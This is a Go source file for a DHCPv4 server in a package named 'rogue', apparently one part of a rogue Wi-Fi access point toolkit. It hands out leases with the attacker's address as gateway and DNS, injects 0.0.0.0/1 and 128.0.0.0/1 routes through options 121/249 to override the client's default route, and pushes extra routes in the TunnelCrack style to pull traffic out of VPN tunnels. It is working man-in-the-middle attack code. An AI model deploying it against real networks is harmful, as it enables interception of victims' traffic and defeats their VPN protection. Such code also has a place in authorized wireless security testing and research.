package rogue

import (
	"bytes"
	"encoding/binary"
	"fmt"
	"net"
	"sync"
	"time"
)

// Minimal DHCPv4 server for the rogue AP, answering DISCOVER/REQUEST with
// OFFER/ACK. Optionally injects the route-overlap trick (options 121/249:
// 0.0.0.0/1 + 128.0.0.0/1 via us) so our gateway outranks the client's
// existing default route.

const (
	dhcpDiscover = 1
	dhcpOffer    = 2
	dhcpRequest  = 3
	dhcpAck      = 5
	dhcpNak      = 6

	dhcpOptMessageType = 53
	dhcpOptServerID    = 54
	dhcpOptRequestedIP = 50
	dhcpOptSubnet      = 1
	dhcpOptRouter      = 3
	dhcpOptDNS         = 6
	dhcpOptLeaseTime   = 51
	dhcpOptClassless   = 121 // classless static routes
	dhcpOptMSClassless = 249 // microsoft variant
	dhcpOptCaptive     = 114 // RFC 8910 Captive-Portal option (URI)
	dhcpOptEnd         = 255
)

var dhcpMagic = []byte{99, 130, 83, 99}

// DHCPConfig configures the built-in DHCP server.
type DHCPConfig struct {
	Gateway      net.IP // our address, e.g. 10.0.0.1
	Subnet       net.IPMask
	PoolStart    net.IP // first leased address
	PoolEnd      net.IP
	DNS          net.IP // DNS server given to clients (default: Gateway)
	RouteOverlap bool
	// Routes are extra classless static routes pushed via options 121/249
	// (e.g. public CIDRs routed via us, TunnelCrack LocalNet style).
	Routes []*net.IPNet
	// CaptivePortal is the RFC 8910 Captive Portal API URI advertised via
	// DHCP option 114 (max 255 bytes).
	CaptivePortal string
	Lease         time.Duration
}

type dhcpLease struct {
	ip  net.IP
	exp time.Time
}

// DHCP Server is a stateful DHCPv4 server answering to parsed requests.
type DHCPServer struct {
	cfg    DHCPConfig
	mu     sync.Mutex
	leases map[string]dhcpLease // client mac -> lease
	next   net.IP
}

func NewDHCPServer(cfg DHCPConfig) *DHCPServer {
	if cfg.DNS == nil {
		cfg.DNS = cfg.Gateway
	}
	if cfg.Lease == 0 {
		cfg.Lease = time.Hour
	}
	// normalize to the 4-byte form: the allocator does 32-bit arithmetic on
	// these and 16-byte representations would read as 0.0.0.0
	cfg.Gateway = dupIP(cfg.Gateway)
	cfg.DNS = dupIP(cfg.DNS)
	cfg.PoolStart = dupIP(cfg.PoolStart)
	cfg.PoolEnd = dupIP(cfg.PoolEnd)
	return &DHCPServer{
		cfg:    cfg,
		leases: make(map[string]dhcpLease),
		next:   dupIP(cfg.PoolStart),
	}
}

func dupIP(ip net.IP) net.IP {
	out := make(net.IP, 4)
	copy(out, ip.To4())
	return out
}

func incIP(ip net.IP) net.IP {
	out := dupIP(ip)
	out[3]++
	return out
}

// parse DHCP options from the payload
func dhcpOptions(payload []byte) (msgType byte, opts map[byte][][]byte) {
	opts = make(map[byte][][]byte)
	// find magic cookie
	idx := bytes.Index(payload, dhcpMagic)
	if idx < 0 {
		return 0, opts
	}
	optsData := payload[idx+4:]
	for i := 0; i < len(optsData); {
		id := optsData[i]
		if id == dhcpOptEnd {
			break
		}
		if id == 0 {
			i++
			continue
		}
		if i+2 > len(optsData) || i+2+int(optsData[i+1]) > len(optsData) {
			break
		}
		l := int(optsData[i+1])
		opts[id] = append(opts[id], optsData[i+2:i+2+l])
		i += 2 + l
	}
	if v, ok := opts[dhcpOptMessageType]; ok && len(v) > 0 && len(v[0]) > 0 {
		msgType = v[0][0]
	}
	return msgType, opts
}

// inOurSubnet returns true when the given address belongs to the configured
// pool subnet.
func (s *DHCPServer) inOurSubnet(ip net.IP) bool {
	network := s.cfg.Gateway.Mask(s.cfg.Subnet)
	return network != nil && ip.Mask(s.cfg.Subnet).Equal(network)
}

// nak builds a DHCPNAK refusing a request, so the client restarts its
// configuration from DISCOVER.
func (s *DHCPServer) nak(req []byte) []byte {
	out := make([]byte, 0, 300)
	out = append(out, 2) // BOOTREPLY
	out = append(out, req[1:4]...)
	out = append(out, req[4:8]...)             // xid
	out = append(out, make([]byte, 16)...)     // secs, flags, ciaddr
	out = append(out, s.cfg.Gateway.To4()...)  // siaddr
	out = append(out, make([]byte, 4)...)      // giaddr
	out = append(out, req[28:44]...)           // chaddr, strict clients verify it
	out = append(out, make([]byte, 64+128)...) // sname + file
	out = append(out, dhcpMagic...)
	out = append(out, dhcpOptMessageType, 1, dhcpNak)
	out = append(out, dhcpOptServerID, byte(len(s.cfg.Gateway.To4())))
	out = append(out, s.cfg.Gateway.To4()...)
	out = append(out, dhcpOptEnd)
	for len(out) < 300 {
		out = append(out, 0)
	}
	return out
}

// Handle processes a raw DHCP payload (starting at the BOOTP op field) and
// returns a reply payload, or nil when the message must be ignored. The
// assigned IP is returned via leased only when a REQUEST finalizes the lease.
func (s *DHCPServer) Handle(payload []byte, clientMAC net.HardwareAddr) (reply []byte, leased net.IP, err error) {
	if len(payload) < 240 {
		return nil, nil, fmt.Errorf("dhcp: truncated packet")
	}
	if payload[0] != 1 { // BOOTREQUEST
		return nil, nil, nil
	}

	msgType, opts := dhcpOptions(payload)
	if msgType != dhcpDiscover && msgType != dhcpRequest {
		return nil, nil, nil
	}

	if msgType == dhcpRequest {
		// a client renewing an address from a foreign subnet (e.g. the pool
		// changed since its lease) must be NAKed, so it restarts with a
		// DISCOVER, instead of being ACKed an address it will reject
		var requested net.IP
		if ciaddr := net.IP(payload[12:16]); !ciaddr.IsUnspecified() {
			requested = ciaddr
		} else if v, ok := opts[dhcpOptRequestedIP]; ok && len(v) > 0 && len(v[0]) == 4 {
			requested = net.IP(v[0])
		}
		if requested != nil && !s.inOurSubnet(requested) {
			return s.nak(payload), nil, nil
		}
	}

	xid := payload[4:8]
	ip := s.leaseFor(clientMAC)
	if ip == nil {
		return nil, nil, fmt.Errorf("dhcp: pool exhausted")
	}

	replyType := byte(dhcpOffer)
	if msgType == dhcpRequest {
		replyType = dhcpAck
	}
	out := make([]byte, 0, 300)
	out = append(out, 2) // BOOTREPLY
	out = append(out, payload[1:4]...)
	out = append(out, xid...)
	out = append(out, 0, 0)                    // secs
	out = append(out, payload[10:12]...)       // flags are copied from the client
	out = append(out, payload[12:16]...)       // ciaddr is copied from the client
	out = append(out, ip...)                   // yiaddr
	out = append(out, s.cfg.Gateway.To4()...)  // siaddr
	out = append(out, 0, 0, 0, 0)              // giaddr
	out = append(out, payload[28:44]...)       // chaddr, strict clients verify it
	out = append(out, make([]byte, 64+128)...) // sname + file
	out = append(out, dhcpMagic...)

	addOpt := func(id byte, val ...byte) {
		out = append(out, id, byte(len(val)))
		out = append(out, val...)
	}

	addOpt(dhcpOptMessageType, replyType)
	addOpt(dhcpOptServerID, s.cfg.Gateway.To4()...)
	addOpt(dhcpOptSubnet, s.cfg.Subnet...)
	addOpt(dhcpOptRouter, s.cfg.Gateway.To4()...)
	addOpt(dhcpOptDNS, s.cfg.DNS.To4()...)
	lease := make([]byte, 4)
	binary.BigEndian.PutUint32(lease, uint32(s.cfg.Lease.Seconds()))
	addOpt(dhcpOptLeaseTime, lease...)

	if s.cfg.RouteOverlap {
		// 0.0.0.0/1 and 128.0.0.0/1 via us (RFC 3442 encoding: width, then
		// significant octets of the destination, then the router)
		routes := []byte{
			1, 0, // 0.0.0.0/1
		}
		routes = append(routes, s.cfg.Gateway.To4()...)
		routes = append(routes, 1, 128)
		routes = append(routes, s.cfg.Gateway.To4()...)
		addOpt(dhcpOptClassless, routes...)
		addOpt(dhcpOptMSClassless, routes...)
	}

	if len(s.cfg.Routes) > 0 {
		// operator-defined classless static routes via us (RFC 3442 encoding)
		routes := []byte{}
		for _, route := range s.cfg.Routes {
			ones, _ := route.Mask.Size()
			routes = append(routes, byte(ones))
			routes = append(routes, route.IP.To4()[:(ones+7)/8]...)
			routes = append(routes, s.cfg.Gateway.To4()...)
		}
		addOpt(dhcpOptClassless, routes...)
		addOpt(dhcpOptMSClassless, routes...)
	}

	if s.cfg.CaptivePortal != "" && len(s.cfg.CaptivePortal) <= 255 {
		addOpt(dhcpOptCaptive, []byte(s.cfg.CaptivePortal)...)
	}

	out = append(out, dhcpOptEnd)
	// pad to the 300 bytes minimum of RFC 951: strict clients (iOS) drop
	// shorter messages
	for len(out) < 300 {
		out = append(out, 0)
	}
	if msgType == dhcpDiscover {
		// an OFFER is not a lease yet, only the REQUEST finalizes it
		return out, nil, nil
	}
	return out, ip, nil
}

// LeaseFor returns the current lease of a client, or nil.
func (s *DHCPServer) LeaseFor(mac net.HardwareAddr) net.IP {
	s.mu.Lock()
	defer s.mu.Unlock()
	if l, ok := s.leases[mac.String()]; ok && time.Now().Before(l.exp) {
		return l.ip
	}
	return nil
}

func (s *DHCPServer) leaseFor(mac net.HardwareAddr) net.IP {
	s.mu.Lock()
	defer s.mu.Unlock()

	// prune expired leases so a flood of unique MACs can not grow the table
	now := time.Now()
	for key, lease := range s.leases {
		if !now.Before(lease.exp) {
			delete(s.leases, key)
		}
	}

	key := mac.String()
	if lease, ok := s.leases[key]; ok && now.Before(lease.exp) {
		return lease.ip
	}

	start := binary.BigEndian.Uint32(s.cfg.PoolStart)
	end := binary.BigEndian.Uint32(s.cfg.PoolEnd)
	cur := binary.BigEndian.Uint32(s.next)

	for attempts := uint32(0); attempts <= end-start; attempts++ {
		candidate := make(net.IP, 4)
		binary.BigEndian.PutUint32(candidate, cur)
		cur++
		if cur > end {
			cur = start
		}

		used := false
		for _, lease := range s.leases {
			if lease.ip.Equal(candidate) && time.Now().Before(lease.exp) {
				used = true
				break
			}
		}
		if !used {
			s.leases[key] = dhcpLease{ip: candidate, exp: time.Now().Add(s.cfg.Lease)}
			s.next = make(net.IP, 4)
			binary.BigEndian.PutUint32(s.next, cur)
			return candidate
		}
	}
	return nil
}
